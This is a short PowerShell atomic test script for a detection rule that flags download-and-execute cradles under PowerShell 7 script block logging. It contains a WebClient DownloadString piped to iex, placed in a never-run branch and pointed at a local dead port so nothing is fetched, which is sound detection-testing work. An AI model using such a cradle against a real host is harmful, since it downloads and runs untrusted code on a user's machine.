# Atomic test - rule c3d4e5f6-9012-4234-9c5d-6e7f8a901a12, PowerShell 7 variant
#   "PowerShell Download-and-Execute Cradle"  (ps_script 4104, PowerShellCore)
#
# Same content as download_cradle_scriptblock.ps1, run by pwsh.exe with the
# PowerShell 7 script block logging policy. The cradle sits in a branch that
# never executes, so nothing is downloaded.
$ErrorActionPreference = 'Stop'
. "$PSScriptRoot\ps_logging_fixture.ps1"
Invoke-AtomicLoggedPowerShell -Engine pwsh -Logging ScriptBlock -ScriptText @'
if ($false) {
    (New-Object Net.WebClient).DownloadString('http://127.0.0.1:9/rustinel-atomic') | iex
}
Write-Output 'rustinel-atomic'
'@
exit 0
